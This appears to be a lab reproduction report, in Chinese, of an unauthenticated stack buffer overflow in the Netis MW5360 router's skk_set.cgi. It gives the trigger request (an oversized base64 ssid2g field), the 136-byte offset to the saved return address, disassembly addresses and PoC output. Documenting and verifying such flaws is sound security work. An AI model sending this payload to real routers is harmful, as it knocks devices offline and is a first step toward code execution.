# VULN-mw5360-07-stkof-quickset-ssid2g —— Netis MW5360 V1.0.1.7563 skk_set.cgi quick_set/ssid2g 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它），函数 `QuickAfter`（0x416b34）
- 类型：CWE-121 栈缓冲区溢出 —— `Base64decode` 把 `ssid2g` 表单值的解码结果无长度检查地写进
  QuickAfter 栈帧里 $fp+0x2c 的 0x80 字节缓冲区
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单 `quick_set=1` + `ssid2g` = 400 个 base64 字符
  （解码为 300 字节）
- 可观察现象（对照 → 触发）：
  - 对照：`quick_set=1&ssid2g=`base64("abcdef") → HTTP 200 `["SUCCESS"]`，`/var/log/boa.log` 无崩溃记录
  - 触发：`ssid2g` = base64(300 个 `'B'`) → HTTP 200 且 **body 为空**（CGI 中途死掉），
    `/var/log/boa.log` 新增 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带 segv_handler
    捕获到 SIGSEGV）；随后的 `skk_set.cgi` 请求返回 `["LOCK"]`（崩溃的 CGI 留下了 `/tmp/lock_all.lock`）
  - `boa` 进程本身仍存活（`GET /login.html` → 200），死掉的只是该次 CGI 子进程
- 证据（本目录）：
  - `evidence/VULN-mw5360-07-stkof-quickset-ssid2g.pcap` —— 78 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-07-stkof-quickset-ssid2g.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；同一溢出可控到保存的 `$ra`（被 0x42424242 覆盖），未进一步验证
代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。
- 不需要非默认配置：容器出厂 MIB 即可（`quick_set` 表项在 `CGI_SET_FUNC_MAP` 第 0 项，w1
  返回 0 后直接进入 w2）。
- 触发只需两个表单字段：`quick_set=1` 与超长 `ssid2g`（base64 编码，解码后 ≥ 137 字节起越界到
  保存的 `$ra`）。
- `quick_set` 路径会执行厂商 shell 脚本（`/bin/script/bridge.sh` 等），向 boa.log 写入与本次
  崩溃无关的脚本输出/语法错误行（如 `/bin/script/time.sh: line 5: syntax error`）；PoC 以
  `segv_handler` 计数与 `skk_set.cgi(segv_handler` 字符串判定崩溃，不受这些行干扰。
- 只影响该次请求的 CGI 子进程：`boa` 仍服务（`/login.html` 200），但 `/tmp/lock_all.lock`
  残留会让后续 skk_set 请求返回 `["LOCK"]`。
- 未验证：真实设备上是否同样，以及该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name <name> <镜像名>`，`docker port <name> 80/tcp` 得宿主端口
- 容器内观测（lab 特有）：需要 `docker exec <name> /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的 segv 记录；真实设备上这一条就是串口/日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/lock_all.lock 不存在）
docker run -itdP --name mw5360_mem <镜像名>
PORT=$(docker port mw5360_mem 80/tcp | sed 's/.*://')
# 等健康检查 healthy / /login.html 200

# 2) 手动跑 PoC（可选先验证；跑完容器就处于崩溃后的 LOCK 态，需换新容器再跑）
python3 poc/vuln-mw5360-07-stkof-quickset-ssid2g.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-07-stkof-quickset-ssid2g.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-07-stkof-quickset-ssid2g \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-07-stkof-quickset-ssid2g.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-07-stkof-quickset-ssid2g \
    --nonce <上一步 nonce> --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-07-stkof-quickset-ssid2g.pcap`，78 帧，32.8 KB
- sha256：`9e4847726976baeaace89e6a458feb759bffae992d759820779ea21cc30b32aa`
- 本次运行 nonce：`RV-091e2bb8617c9acc76d9a2b4`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，
  repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56250,http -Y http`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → 200（frame 21，
    对照：未登录 `login_flag=0`）
  - frame 30: `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 27：`quick_set=1&ssid2g=YWJjZGVm`）
    → frame 35: 200，body `["SUCCESS"]`
  - frame 44: `POST /cgi-bin/skk_set.cgi`（触发，Content-Length 419：`quick_set=1&ssid2g=QkJC…`，
    400 个 base64 字符）→ frame 48: 200，body **为空**
  - frame 58: `POST /cgi-bin/skk_set.cgi`（崩溃后，Content-Length 11：`quick_set=1`）
    → frame 63: 200，body `["LOCK"]`
  - frame 71: `GET /login.html` → frame 73: 200
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56250

### 5.2 关键响应 / 日志

PoC 在抓包 run（同 nonce）复跑时的输出：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: quick_set=1 & ssid2g=base64('abcdef') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short ssid2g adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: ssid2g=base64(300 bytes) does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail=/bin/script/time.sh: line 5: syntax error: unexpected "(" | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi quick_set=1&ssid2g=<400 b64 chars> crashed netis.cgi in QuickAfter (Base64decode into 0x80 stack buffer): ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
`/tmp/lock_all.lock` 存在；`netis.cgi` 子进程已消失、`boa` 仍在。

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项
  `{char *name; handler w1; fn w2; char *w3; arg w4}`）。第 0 项（0x43b2a0）：
  `name="quick_set"`，`w1=0x416880 (QuickStop)`，`w2=0x416b34 (QuickAfter)`，
  `w3=0x427f6c ("/bin/script/bridge.sh")`。
- loop_set 对参数里出现名字的表项调用 `w1(params, name)`（jalr @0x4194ec）；w1 返回 0 后调
  `setTblList`（0x419594 → 0x41653c）；随后检查表项 w2（entry+8，0x419634）与 w3（entry+0xc，
  0x419658）非空，走 `jalr` @0x4196b0 调用 `w2(params, w3)`，
  即 `QuickAfter(params, "/bin/script/bridge.sh")`。
- `QuickAfter`（0x416b34）栈帧 0xb8：`sw $ra, 0xb4($sp)`、`sw $fp, 0xb0($sp)`：
  - 0x416bf4：`get_form_value(params, "ssid2g")`（字符串 0x427bcc）
  - 0x416c18：`Base64decode(plt 0x42a370)`，$a0=`$fp+0x2c`，$a1=`ssid2g` 值 —— 无长度检查
  - 0x416c38：`strcpy(plt 0x429a50)`，`$fp+0x2c` → `*(0x43b8e0)+0x62ca`
  - 0x416c80：`memset($fp+0x2c, 0, 0x80)`；0x416c94：`apmib_get(0x159, $fp+0x2c)` —— 同一槽位
    是 0x80 字节缓冲区
  - 0x416d6c：`lw $ra, 0xb4($sp)` / 0x416d78 `jr $ra`：保存的 `$ra` 在 `$fp+0xb4`
- `0xb4 - 0x2c = 0x88 = 136` 字节：解码结果 ≥ 137 字节就覆盖保存的 `$ra`（以及保存的 `$fp`）。
  400 个 base64 字符 → 300 字节 → 越过 0x80 缓冲区 172 字节，`$ra` 被 `0x42424242` 覆盖。
- `ssid2g` 字符串 0x427bcc 在 netis.cgi 里只有 QuickAfter 引用（0x416bd8/0x416bf0/0x416c60…），
  因此这条路径的溢出点唯一。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `quick_set=1&ssid2g=`base64("abcdef") | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | `ssid2g`=base64(300 个 `'B'`) | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩溃后状态翻转」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 `0x42424242`（`'B'*4`），足以稳定崩溃；但未构造
  可控跳转（需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只
  到“可覆盖 `$ra` 的四字节”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍无需登录未验证。
- **阈值未精确量化**：已测 6 字节（base64 8 字符）不崩、300 字节崩；精确临界值未逐字节标定
  （静态距离 `0x88 = 136`，含 NUL 需 ≥137 字节解码输出）。
- 同函数里 `usb3gEnabled`/`usb3gPinCode`/`usb3gApn` 走 Base4GConfig（0x416afc），未逐一测其
  是否也能溢出。
- 未确认 `quick_set` 表项 w1（QuickStop）在其它参数组合下是否也有类似溢出。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`（同 skk_set.cgi 分发链的
  另一处栈溢出），`REPORT-VULN-mw5360-01-cmdinj-settools.md` 等
